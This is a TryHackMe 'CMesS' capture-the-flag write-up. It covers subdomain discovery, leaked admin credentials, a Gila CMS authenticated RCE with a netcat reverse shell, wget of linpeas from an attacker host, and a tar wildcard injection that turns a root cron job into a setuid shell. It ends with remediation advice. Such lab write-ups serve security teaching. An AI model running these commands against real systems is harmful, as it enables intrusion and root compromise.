# CMesS — TryHackMe (Medium)

**Techniques:** Subdomain discovery, Gila CMS authenticated file-upload
RCE, backup password leak via linpeas, tar wildcard injection in a root
cron job

## Overview

A Gila CMS install with a hidden dev subdomain that leaks working admin
credentials on its login page. The CMS version has a known authenticated
RCE through its file uploader. From www-data, linpeas turns up a backup
password file giving SSH access as a real user, and a classic tar
wildcard injection in a root cron job finishes the job.

## Recon

```bash
echo "10.112.164.238 cmess.thm" | sudo tee -a /etc/hosts
```

```bash
nmap -sC -sV -Pn 10.112.164.238
```

```
22/tcp open  ssh     OpenSSH 7.2p2
80/tcp open  http    Apache 2.4.18 — Gila CMS
```

`robots.txt` disallows `/src/`, `/themes/`, `/lib/`, confirming Gila CMS.

```bash
gobuster dir -u http://cmess.thm -w /usr/share/wordlists/dirb/common.txt
```

```
/admin
```

```bash
subfinder -d cmess.thm
```

```
dev.cmess.thm
```

## Credentials Leaked on the Dev Subdomain

The dev subdomain's login page displays working credentials directly:

![Credentials exposed on dev subdomain](images/dev-subdomain-creds.png)

```
Email: andre@cmess.thm
Password: [REDACTED]
```

![Logging into the admin panel](images/admin-login.png)

The admin panel reveals the Gila CMS version and a file upload feature:

![CMS version and file uploader](images/cms-version-uploader.png)

## Exploitation: Gila CMS Authenticated RCE

Searching for a public exploit matching the version:

```
https://www.exploit-db.com/exploits/51569
```

![Running the exploit](images/exploit-running.png)

```bash
nc -lvnp 4444
```

```
Connection received on 10.112.164.238 36078
```

Lands a shell as `www-data`.

## Privilege Escalation Recon

```bash
python3 -m http.server 8000   # attacker
wget http://<attacker-ip>:8000/linpeas.sh -O /tmp/linpeas.sh
```

linpeas flags a readable backup file:

```bash
cat /opt/.password.bak
```

```
andres backup password
[REDACTED]
```

```bash
ssh andre@10.112.164.238
```

## User Flag

```bash
cat user.txt
```

```
thm{[REDACTED]}
```

## Privilege Escalation: Tar Wildcard Injection

```bash
cat /etc/crontab
```

```
*/2 * * * * root  cd /home/andre/backup && tar -zcf /tmp/andre_backup.tar.gz *
```

Running `tar` with a bare `*` in a directory the user controls is the
classic wildcard injection: `tar` expands `*` into the directory's file
list, so a filename that looks like a `tar` option gets interpreted as one.

```bash
cd /home/andre/backup
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash;' > shell.sh
chmod +x shell.sh
```

Planting two specially-named files makes `tar`'s wildcard expansion treat
them as `--checkpoint`/`--checkpoint-action` options instead of plain
filenames:

```bash
echo "" > --checkpoint=1
echo "" > --checkpoint-action=exec=sh shell.sh
```

When the cron job fires (as root), it runs `shell.sh` instead of just
archiving files:

```bash
ls -la /tmp/bash
```

```
-rwsr-sr-x 1 root root 1037528 /tmp/bash
```

```bash
/tmp/bash -p
whoami
# root
cat /root/root.txt
```

```
thm{[REDACTED]}
```

## Fix It

- Don't expose working credentials on a dev/staging subdomain, especially
  ones reused on production.
- Keep CMS installs patched; Gila CMS's file uploader had a known
  authenticated RCE.
- Don't store backup passwords in plaintext files readable by a
  compromised web user.
- Never run `tar` with a bare wildcard (`*`) in a cron job, especially as
  root, over a directory a lower-privileged user can write to. Use `--`
  or explicit paths instead of glob expansion.
